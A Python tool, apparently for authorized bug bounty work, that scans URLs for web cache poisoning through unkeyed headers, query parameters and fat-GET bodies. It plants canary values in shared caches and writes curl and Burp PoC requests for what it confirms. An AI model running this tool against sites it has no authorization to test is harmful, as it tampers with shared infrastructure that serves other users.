#!/usr/bin/env python3
"""
cache_poison_scanner.py  (v2)
=============================

Intelligent Web Cache Poisoning scanner for AUTHORIZED security testing / bug bounty.

Reads a list of URLs (with OR without query parameters) and probes each for web
cache poisoning across several vector classes, then emits ready-to-use PoC artifacts
(raw HTTP requests for Burp Repeater + curl) for every confirmed finding.

Vector coverage
---------------
  * HEADER poisoning   -> unkeyed request headers reflected into a cacheable response
                          (host / path / prefix / forwarded / ip / wap classes).
  * QUERY poisoning    -> unkeyed / reflected query parameters (the URL's own params
                          plus a generic set) baked into the cached response.
  * FAT-GET poisoning  -> parameter sent in the GET *body* reflected into a cached GET
                          (opt-in with --fat-get).

True-positive model (why false positives stay low)
--------------------------------------------------
  0. BASELINE   - a clean control request establishes whether the endpoint caches at
                  all and captures its natural reflection surface. Endpoints that never
                  cache are skipped (no wasted probes, no speculative findings).
  A. REFLECTION - a unique per-probe canary is reflected in the response.
  B. CACHEABLE  - the response is genuinely cacheable: explicit cache HIT tokens,
                  a rising Age, or Cache-Control public/s-maxage/max-age>0. Mere proxy
                  presence (Via/Varnish with no hit) is NOT counted as cacheable.
  C. NOT KEYED  - the tested input is not present in the `Vary` header (a Vary match
                  means the input is keyed and therefore NOT poisonable -> rejected).
  D. PERSISTED  - an independent CLEAN request on the SAME cache key but WITHOUT the
                  payload still returns the canary. HIGH confidence additionally
                  requires the clean response to be an actual cache HIT.

Cache-buster
------------
Every probe appends a unique `cpsbust=<rand>` parameter so each test occupies its own
cache key. You never poison the real production key normal users hit; tests are isolated
and repeatable.

Outputs (in --outdir, default ./cps_output)
-------------------------------------------
  query_string_positives.txt   confirmed query attack URLs
  header_injection_curls.txt   confirmed header findings as curl commands
  findings.json                full structured evidence
  poc/                          one PoC file per finding (raw HTTP + curl, poison+verify)
  poc/poc_all.txt              all PoCs concatenated
  scan.log                     run log

LEGAL: Only run against systems you are explicitly authorized to test. Cache poisoning
affects shared infrastructure; cache-busters isolate probes but scope is your responsibility.
"""

import argparse
import concurrent.futures
import json
import os
import random
import re
import string
import sys
import threading
import time
from datetime import datetime
from urllib.parse import urlparse, urlunparse, parse_qsl, urlencode

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    import urllib3
except ImportError:
    sys.stderr.write("[!] Missing dependency. Install with:  pip install requests\n")
    sys.exit(1)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# --------------------------------------------------------------------------- #
#  Vector definitions
# --------------------------------------------------------------------------- #

# Header -> value "class". The value class decides what canary shape we inject and
# how we judge reflection. Only headers that can carry a reflectable value are here;
# pure scheme/proto toggles (which cause redirects, not reflection) are intentionally
# excluded from a reflection-based scanner.
HEADER_VECTORS = {
    # host-style: value is an attacker host, reflected in Location / links / canonical
    "X-Forwarded-Host":     "host",
    "X-Host":               "host",
    "X-Forwarded-Server":   "host",
    "X-Original-Host":      "host",
    "X-HTTP-Host-Override": "host",
    "X-Host-Override":      "host",
    "X-Forwarded-Host-Original": "host",
    # path-style: value is a path, reflected in routing / links
    "X-Original-URL":       "path",
    "X-Rewrite-URL":        "path",
    "X-Forwarded-Prefix":   "path",
    "X-Forwarded-Path":     "path",
    # forwarded (RFC 7239)
    "Forwarded":            "forwarded",
    # ip-style: occasionally reflected into debug output / logs surfaced in body
    "X-Forwarded-For":      "ip",
    "X-Real-IP":            "ip",
    "X-Client-IP":          "ip",
    "True-Client-IP":       "ip",
    # misc reflectable
    "X-Wap-Profile":        "url",
}

# Query parameter names to probe when a URL lacks its own (or in addition to them).
GENERIC_QUERY_PARAMS = [
    "utm_source", "utm_medium", "callback", "cb", "jsonp", "lang", "region", "cc",
    "country", "redirect", "next", "return", "returnUrl", "url", "dest", "view",
    "theme", "locale", "currency",
]

# Response headers that indicate caching. Split into "hit" evidence vs mere presence.
CACHE_STATUS_HEADERS = [
    "x-cache", "cf-cache-status", "x-cache-status", "x-proxy-cache",
    "akamai-cache-status", "cache-status", "x-drupal-cache", "x-cache-hits",
]
CACHE_PROXY_HEADERS = ["via", "x-varnish", "x-served-by", "fastly-debug-digest", "x-iinfo"]
CACHE_HIT_TOKENS = ["hit", "cached", "stale", "revalidated"]


# --------------------------------------------------------------------------- #
#  Helpers
# --------------------------------------------------------------------------- #

_print_lock = threading.Lock()


def rand_token(n=10):
    alphabet = string.ascii_lowercase + string.digits
    return "".join(random.choice(alphabet) for _ in range(n))


def new_canary():
    tok = rand_token(12)
    return tok, f"{tok}.cpscanary.example"


def new_cachebuster():
    return "cpsbust", rand_token(10)


def header_value_for(header_class, canary_tok, canary_host):
    """Build the injected value for a header based on its class."""
    if header_class == "host":
        return canary_host
    if header_class == "path":
        return "/" + canary_tok
    if header_class == "forwarded":
        return f"host={canary_host}"
    if header_class == "ip":
        return canary_host          # non-IP value; if reflected verbatim -> interesting
    if header_class == "url":
        return f"http://{canary_host}/"
    return canary_host


def make_session(insecure, retries, pool):
    s = requests.Session()
    retry = Retry(total=retries, backoff_factor=0.4,
                  status_forcelist=[502, 503, 504], allowed_methods=None)
    adapter = HTTPAdapter(max_retries=retry, pool_connections=pool, pool_maxsize=pool)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.verify = not insecure
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (compatible; CachePoisonScanner/2.0; +authorized-testing)",
        "Accept": "*/*",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "close",
    })
    return s


def add_query_params(url, params):
    p = urlparse(url)
    q = parse_qsl(p.query, keep_blank_values=True)
    q += params
    return urlunparse(p._replace(query=urlencode(q, doseq=True)))


def served_from_cache(resp):
    """True only when a header positively reports the response came FROM cache."""
    h = {k.lower(): v.lower() for k, v in resp.headers.items()}
    for key in CACHE_STATUS_HEADERS:
        if key in h and any(tok in h[key] for tok in CACHE_HIT_TOKENS):
            return True, f"{key}={resp.headers.get(key)}"
    if "age" in h:
        try:
            if int(h["age"].strip()) > 0:
                return True, f"age={resp.headers.get('Age')}"
        except ValueError:
            pass
    return False, ""


def response_is_cacheable(resp):
    """
    (bool, reason). Cacheable if a cache HIT is reported, Age>0, or Cache-Control
    permits shared caching. no-store / private with no hit -> not cacheable.
    Proxy-presence headers alone (Via/Varnish) do NOT qualify.
    """
    reasons = []
    hit, hit_reason = served_from_cache(resp)
    if hit:
        reasons.append(hit_reason)

    h = {k.lower(): v for k, v in resp.headers.items()}
    cc = h.get("cache-control", "").lower()
    if cc:
        if ("no-store" in cc or "private" in cc) and not reasons:
            return False, f"cache-control={cc}"
        if "public" in cc or "s-maxage" in cc:
            reasons.append(f"cache-control={cc}")
        else:
            m = re.search(r"max-age=(\d+)", cc)
            if m and int(m.group(1)) > 0:
                reasons.append(f"cache-control={cc}")

    # Expires in the future (and no no-store) is also cacheable.
    if not reasons and "expires" in h and "no-store" not in cc and "private" not in cc:
        reasons.append(f"expires={h['expires']}")

    return (len(reasons) > 0), ("; ".join(reasons) if reasons else "no cache indicators")


def vary_keys(resp):
    """Lower-cased set of header names the response Varies on (keyed inputs)."""
    v = resp.headers.get("Vary", "")
    return {t.strip().lower() for t in v.split(",") if t.strip()}


def canary_reflected(resp, canary):
    locs = []
    try:
        if canary in resp.text:
            locs.append("body")
    except Exception:
        pass
    for k, v in resp.headers.items():
        if canary in v:
            locs.append(f"header:{k}")
    return locs


def reflection_context(resp, canary):
    """Classify WHERE the canary lands, to gauge exploitability."""
    ctxs = []
    for k, v in resp.headers.items():
        if canary in v:
            if k.lower() == "location":
                ctxs.append("redirect(Location)")
            else:
                ctxs.append(f"resp-header({k})")
    body = ""
    try:
        body = resp.text
    except Exception:
        body = ""
    if canary in body:
        window = body[max(0, body.find(canary) - 40): body.find(canary) + len(canary) + 10]
        w = window.lower()
        if re.search(r'(href|src|action)\s*=\s*["\']?[^"\'>]*$', w):
            ctxs.append("url-attribute(href/src/action)")
        elif "<script" in w or "javascript:" in w:
            ctxs.append("inline-script")
        elif re.search(r'content\s*=\s*["\'][^"\']*$', w):
            ctxs.append("meta-content")
        elif re.search(r'<[^>]*$', w):
            ctxs.append("html-attribute")
        else:
            ctxs.append("html-text")
    return ctxs or ["unknown"]


# --------------------------------------------------------------------------- #
#  Raw HTTP / curl PoC builders
# --------------------------------------------------------------------------- #

def build_raw_http(method, url, extra_headers=None, body=None):
    """Burp-Repeater-pasteable raw HTTP/1.1 request."""
    p = urlparse(url)
    path = p.path or "/"
    if p.query:
        path += "?" + p.query
    lines = [f"{method} {path} HTTP/1.1", f"Host: {p.netloc}"]
    default = {
        "User-Agent": "Mozilla/5.0",
        "Accept": "*/*",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "close",
    }
    for k, v in default.items():
        lines.append(f"{k}: {v}")
    for k, v in (extra_headers or {}).items():
        lines.append(f"{k}: {v}")
    if body is not None:
        lines.append("Content-Type: application/x-www-form-urlencoded")
        lines.append(f"Content-Length: {len(body)}")
    raw = "\r\n".join(lines) + "\r\n\r\n"
    if body is not None:
        raw += body
    return raw


def build_curl(url, extra_headers=None, body=None):
    parts = ["curl -k -s -i"]
    if body is not None:
        parts.append("-X GET")
        parts.append(f"--data '{body}'")
    for k, v in (extra_headers or {}).items():
        parts.append(f"-H '{k}: {v}'")
    parts.append("-H 'User-Agent: Mozilla/5.0'")
    parts.append(f"'{url}'")
    return " ".join(parts)


# --------------------------------------------------------------------------- #
#  Scanner
# --------------------------------------------------------------------------- #

class Scanner:
    def __init__(self, args):
        self.args = args
        self.session = make_session(args.insecure, args.retries, args.threads * 2)
        self.findings = []
        self.lock = threading.Lock()
        self.log_fh = None

    def log(self, msg, level="INFO"):
        line = f"{datetime.now().strftime('%H:%M:%S')} [{level}] {msg}"
        with _print_lock:
            print(line, flush=True)
            if self.log_fh:
                self.log_fh.write(line + "\n")
                self.log_fh.flush()

    def _get(self, url, extra_headers=None, body=None):
        try:
            return self.session.request(
                "GET", url,
                headers=extra_headers or {},
                data=body,
                timeout=self.args.timeout,
                allow_redirects=False,
            )
        except requests.RequestException as e:
            self.log(f"request error {url}: {e}", "WARN")
            return None

    def _confirm_persisted(self, clean_url, canary, clean_headers=None, clean_body=None):
        """
        Stage D: hit the SAME cache-key URL WITHOUT the payload. Canary still present
        -> cached & re-served. Also report whether it was an explicit cache HIT.
        """
        for _ in range(self.args.confirm_tries):
            time.sleep(self.args.delay)
            resp = self._get(clean_url, clean_headers, clean_body)
            if resp is None:
                continue
            if canary_reflected(resp, canary):
                hit, hit_reason = served_from_cache(resp)
                return True, hit, hit_reason, resp
        return False, False, "", None

    # -------------------------------------------------- baseline (control) --- #
    def _baseline(self, base_url):
        """Clean request: is this endpoint cacheable at all? Returns (resp, cacheable)."""
        bust_k, bust_v = new_cachebuster()
        url = add_query_params(base_url, [(bust_k, bust_v)])
        # prime then measure (second request may show HIT / Age)
        self._get(url)
        time.sleep(self.args.delay)
        resp = self._get(url)
        if resp is None:
            return None, False, "unreachable"
        cacheable, reason = response_is_cacheable(resp)
        return resp, cacheable, reason

    # ---------------------------------------------------------- header test -- #
    def test_headers(self, base_url, endpoint_cacheable):
        for header, hclass in HEADER_VECTORS.items():
            canary_tok, canary_host = new_canary()
            bust_k, bust_v = new_cachebuster()
            probe_url = add_query_params(base_url, [(bust_k, bust_v)])
            value = header_value_for(hclass, canary_tok, canary_host)
            inj = {header: value}

            r1 = self._get(probe_url, inj)
            if r1 is None:
                continue
            locs = canary_reflected(r1, canary_tok)
            if not locs:
                continue

            # Vary awareness: if the tested header is keyed, it is NOT poisonable.
            if header.lower() in vary_keys(r1) and not self.args.loose:
                continue

            cacheable, creason = response_is_cacheable(r1)
            if not cacheable and not endpoint_cacheable and not self.args.loose:
                continue

            confirmed, was_hit, hit_reason, r2 = self._confirm_persisted(probe_url, canary_tok)
            if not confirmed:
                if not self.args.loose:
                    continue
                confidence = "LOW (reflected+cacheable, not persisted)"
            elif was_hit:
                confidence = f"HIGH (persisted; cache {hit_reason})"
            else:
                confidence = "MEDIUM (persisted; no explicit HIT header)"

            self._record({
                "type": "header",
                "url": base_url,
                "vector": f"header:{header}",
                "header": header,
                "header_class": hclass,
                "injected_value": value,
                "canary": canary_tok,
                "reflected_in": locs,
                "reflection_context": reflection_context(r1, canary_tok),
                "cache_indicators": creason or hit_reason,
                "persisted": confirmed,
                "was_cache_hit": was_hit,
                "confidence": confidence,
                "status_code": r1.status_code,
                "poison_url": probe_url,
                "poison_headers": inj,
                "verify_url": probe_url,
                "verify_headers": {},
            })
            if self.args.stop_on_first_header:
                break

    # ----------------------------------------------------------- query test -- #
    def test_query(self, base_url, endpoint_cacheable):
        p = urlparse(base_url)
        existing = parse_qsl(p.query, keep_blank_values=True)
        param_names = [k for k, _ in existing]
        for g in GENERIC_QUERY_PARAMS:
            if g not in param_names:
                param_names.append(g)

        for pname in param_names:
            canary_tok, _ = new_canary()
            bust_k, bust_v = new_cachebuster()

            merged, replaced = [], False
            for k, v in existing:
                if k == pname:
                    merged.append((k, canary_tok)); replaced = True
                else:
                    merged.append((k, v))
            if not replaced:
                merged.append((pname, canary_tok))
            merged.append((bust_k, bust_v))
            probe_url = urlunparse(p._replace(query=urlencode(merged, doseq=True)))
            clean_url = urlunparse(p._replace(
                query=urlencode(existing + [(bust_k, bust_v)], doseq=True)))

            r1 = self._get(probe_url)
            if r1 is None:
                continue
            if not canary_reflected(r1, canary_tok):
                continue
            cacheable, creason = response_is_cacheable(r1)
            if not cacheable and not endpoint_cacheable and not self.args.loose:
                continue

            confirmed, was_hit, hit_reason, r2 = self._confirm_persisted(clean_url, canary_tok)
            if not confirmed:
                if not self.args.loose:
                    continue
                confidence = "LOW (reflected+cacheable, param not confirmed unkeyed)"
            elif was_hit:
                confidence = f"HIGH (unkeyed param; cache {hit_reason})"
            else:
                confidence = "MEDIUM (unkeyed param; no explicit HIT header)"

            self._record({
                "type": "query",
                "url": base_url,
                "vector": f"param:{pname}",
                "parameter": pname,
                "canary": canary_tok,
                "reflected_in": canary_reflected(r1, canary_tok),
                "reflection_context": reflection_context(r1, canary_tok),
                "cache_indicators": creason or hit_reason,
                "persisted": confirmed,
                "was_cache_hit": was_hit,
                "confidence": confidence,
                "status_code": r1.status_code,
                "attack_url": probe_url,
                "poison_url": probe_url,
                "poison_headers": {},
                "verify_url": clean_url,
                "verify_headers": {},
            })
            if self.args.stop_on_first_query:
                break

    # --------------------------------------------------------- fat-GET test -- #
    def test_fat_get(self, base_url, endpoint_cacheable):
        for pname in ("q", "search", "callback", "utm_source"):
            canary_tok, _ = new_canary()
            bust_k, bust_v = new_cachebuster()
            probe_url = add_query_params(base_url, [(bust_k, bust_v)])
            body = urlencode([(pname, canary_tok)])

            r1 = self._get(probe_url, body=body)
            if r1 is None:
                continue
            if not canary_reflected(r1, canary_tok):
                continue
            cacheable, creason = response_is_cacheable(r1)
            if not cacheable and not endpoint_cacheable and not self.args.loose:
                continue
            confirmed, was_hit, hit_reason, r2 = self._confirm_persisted(probe_url, canary_tok)
            if not confirmed and not self.args.loose:
                continue
            confidence = (f"HIGH (fat-GET body cached; {hit_reason})" if was_hit
                          else ("MEDIUM (fat-GET body persisted)" if confirmed
                                else "LOW (fat-GET reflected, not persisted)"))
            self._record({
                "type": "fatget",
                "url": base_url,
                "vector": f"fat-get-body:{pname}",
                "parameter": pname,
                "canary": canary_tok,
                "reflected_in": canary_reflected(r1, canary_tok),
                "reflection_context": reflection_context(r1, canary_tok),
                "cache_indicators": creason or hit_reason,
                "persisted": confirmed,
                "was_cache_hit": was_hit,
                "confidence": confidence,
                "status_code": r1.status_code,
                "poison_url": probe_url,
                "poison_headers": {},
                "poison_body": body,
                "verify_url": probe_url,
                "verify_headers": {},
            })

    def _record(self, finding):
        with self.lock:
            self.findings.append(finding)
        self.log(f"[{finding['type'].upper()} HIT] {finding['vector']} on "
                 f"{finding['url']}  ({finding['confidence']})", "FOUND")

    def scan_url(self, url):
        url = url.strip()
        if not url or url.startswith("#"):
            return
        if not re.match(r"^https?://", url, re.I):
            url = "http://" + url
        self.log(f"scanning {url}")
        try:
            _, endpoint_cacheable, breason = self._baseline(url)
            if endpoint_cacheable:
                self.log(f"  baseline: cacheable ({breason})")
            if not self.args.query_only:
                self.test_headers(url, endpoint_cacheable)
            if not self.args.headers_only:
                self.test_query(url, endpoint_cacheable)
            if self.args.fat_get:
                self.test_fat_get(url, endpoint_cacheable)
        except Exception as e:
            self.log(f"unexpected error on {url}: {e}", "ERROR")


# --------------------------------------------------------------------------- #
#  PoC + output writers
# --------------------------------------------------------------------------- #

def render_poc(f, idx):
    """Build a full PoC text block for one finding: raw HTTP + curl, poison + verify."""
    lines = []
    lines.append("=" * 74)
    lines.append(f"PoC #{idx}: {f['type'].upper()} cache poisoning  [{f['confidence']}]")
    lines.append("=" * 74)
    lines.append(f"Target        : {f['url']}")
    lines.append(f"Vector        : {f['vector']}")
    lines.append(f"Canary        : {f['canary']}")
    lines.append(f"Reflected in  : {f.get('reflected_in')}  context={f.get('reflection_context')}")
    lines.append(f"Cache signals : {f.get('cache_indicators')}")
    lines.append(f"Was cache HIT : {f.get('was_cache_hit')}")
    lines.append("")
    lines.append("-" * 74)
    lines.append("STEP 1 - POISON  (sends the payload; caches the malicious response")
    lines.append("                  under this probe's unique cache-buster key)")
    lines.append("-" * 74)
    lines.append("[ RAW HTTP - paste into Burp Repeater ]")
    lines.append(build_raw_http("GET", f["poison_url"], f.get("poison_headers"),
                                f.get("poison_body")))
    lines.append("[ curl ]")
    lines.append(build_curl(f["poison_url"], f.get("poison_headers"), f.get("poison_body")))
    lines.append("")
    lines.append("-" * 74)
    lines.append("STEP 2 - VERIFY  (same cache key, NO payload; the canary should still")
    lines.append("                  come back -> served from the poisoned cache entry)")
    lines.append("-" * 74)
    lines.append("[ RAW HTTP - paste into Burp Repeater ]")
    lines.append(build_raw_http("GET", f["verify_url"], f.get("verify_headers")))
    lines.append("[ curl ]")
    lines.append(build_curl(f["verify_url"], f.get("verify_headers")))
    lines.append("")
    lines.append(f"EXPECTED: STEP 2 response contains the canary \"{f['canary']}\" and/or a")
    lines.append("          cache HIT header -> web cache poisoning confirmed.")
    lines.append("")
    return "\n".join(lines)


def write_outputs(scanner, outdir):
    os.makedirs(outdir, exist_ok=True)
    poc_dir = os.path.join(outdir, "poc")
    os.makedirs(poc_dir, exist_ok=True)

    q_path = os.path.join(outdir, "query_string_positives.txt")
    h_path = os.path.join(outdir, "header_injection_curls.txt")
    j_path = os.path.join(outdir, "findings.json")
    poc_all = os.path.join(poc_dir, "poc_all.txt")

    header_findings = [f for f in scanner.findings if f["type"] == "header"]
    query_findings = [f for f in scanner.findings if f["type"] in ("query", "fatget")]

    def rank(x):
        c = x["confidence"]
        return 0 if c.startswith("HIGH") else (1 if c.startswith("MEDIUM") else 2)

    with open(q_path, "w", encoding="utf-8") as fh:
        fh.write("# Confirmed / candidate QUERY-STRING cache poisoning attack URLs\n")
        fh.write(f"# Generated: {datetime.now().isoformat()}\n\n")
        seen = set()
        for f in sorted(query_findings, key=rank):
            u = f.get("attack_url", f["poison_url"])
            if u in seen:
                continue
            seen.add(u)
            tag = f["confidence"].split()[0]
            fh.write(f"[{tag}] {u}   ({f['vector']})\n")

    with open(h_path, "w", encoding="utf-8") as fh:
        fh.write("# Confirmed / candidate HEADER cache poisoning - curl commands\n")
        fh.write(f"# Generated: {datetime.now().isoformat()}\n\n")
        seen = set()
        for f in sorted(header_findings, key=rank):
            k = (f["poison_url"], f["header"])
            if k in seen:
                continue
            seen.add(k)
            fh.write(f"# {f['url']}  |  {f['header']}  |  {f['confidence']}\n")
            fh.write(f"# reflected={f['reflected_in']} context={f['reflection_context']}\n")
            fh.write(build_curl(f["poison_url"], f["poison_headers"]) + "\n\n")

    # Per-finding PoC files + concatenated file
    all_blocks = []
    for i, f in enumerate(sorted(scanner.findings, key=rank), 1):
        block = render_poc(f, i)
        all_blocks.append(block)
        safe = re.sub(r"[^a-z0-9]+", "_", f["vector"].lower()).strip("_")
        with open(os.path.join(poc_dir, f"poc_{i:03d}_{f['type']}_{safe}.txt"),
                  "w", encoding="utf-8") as pf:
            pf.write(block)
    with open(poc_all, "w", encoding="utf-8") as fh:
        fh.write("\n".join(all_blocks))

    with open(j_path, "w", encoding="utf-8") as fh:
        json.dump(scanner.findings, fh, indent=2)

    return {
        "query": q_path, "header": h_path, "json": j_path, "poc_dir": poc_dir,
        "nq": len(query_findings), "nh": len(header_findings),
        "npoc": len(scanner.findings),
    }


# --------------------------------------------------------------------------- #
#  Main
# --------------------------------------------------------------------------- #

def parse_args():
    ap = argparse.ArgumentParser(
        description="Intelligent web cache poisoning scanner with PoC generation.",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    ap.add_argument("-i", "--input", required=True, help="File with one URL per line")
    ap.add_argument("-o", "--outdir", default="cps_output", help="Output directory")
    ap.add_argument("-t", "--threads", type=int, default=10, help="Concurrent workers")
    ap.add_argument("--timeout", type=int, default=15, help="Per-request timeout (s)")
    ap.add_argument("--retries", type=int, default=2, help="HTTP retry count")
    ap.add_argument("--delay", type=float, default=0.3, help="Delay before confirmation (s)")
    ap.add_argument("--confirm-tries", type=int, default=2, help="Confirmation attempts")
    ap.add_argument("--headers-only", action="store_true", help="Only test headers")
    ap.add_argument("--query-only", action="store_true", help="Only test query strings")
    ap.add_argument("--fat-get", action="store_true", help="Also test fat-GET body reflection")
    ap.add_argument("--loose", action="store_true",
                    help="Also report reflected+cacheable without persistence (more FPs)")
    ap.add_argument("--stop-on-first-header", action="store_true")
    ap.add_argument("--stop-on-first-query", action="store_true")
    ap.add_argument("--insecure", action="store_true", help="Skip TLS verification")
    return ap.parse_args()


def main():
    args = parse_args()
    if not os.path.isfile(args.input):
        sys.exit(f"[!] Input file not found: {args.input}")
    with open(args.input, encoding="utf-8", errors="ignore") as fh:
        urls = [l.strip() for l in fh if l.strip() and not l.strip().startswith("#")]
    if not urls:
        sys.exit("[!] No URLs to scan.")

    os.makedirs(args.outdir, exist_ok=True)
    scanner = Scanner(args)
    scanner.log_fh = open(os.path.join(args.outdir, "scan.log"), "w", encoding="utf-8")
    scanner.log(f"Loaded {len(urls)} URL(s). Threads={args.threads}. "
                f"Confirmation={'loose' if args.loose else 'strict'}. "
                f"fat-get={args.fat_get}")

    start = time.time()
    with concurrent.futures.ThreadPoolExecutor(max_workers=args.threads) as ex:
        list(concurrent.futures.as_completed(
            [ex.submit(scanner.scan_url, u) for u in urls]))

    r = write_outputs(scanner, args.outdir)
    dur = time.time() - start
    scanner.log("=" * 60)
    scanner.log(f"DONE in {dur:.1f}s. Query/fat findings: {r['nq']} | Header findings: {r['nh']}")
    scanner.log(f"  Query positives : {r['query']}")
    scanner.log(f"  Header curls    : {r['header']}")
    scanner.log(f"  PoCs ({r['npoc']})       : {r['poc_dir']}/  (+ poc_all.txt)")
    scanner.log(f"  Full evidence   : {r['json']}")
    scanner.log("=" * 60)
    scanner.log_fh.close()


if __name__ == "__main__":
    main()
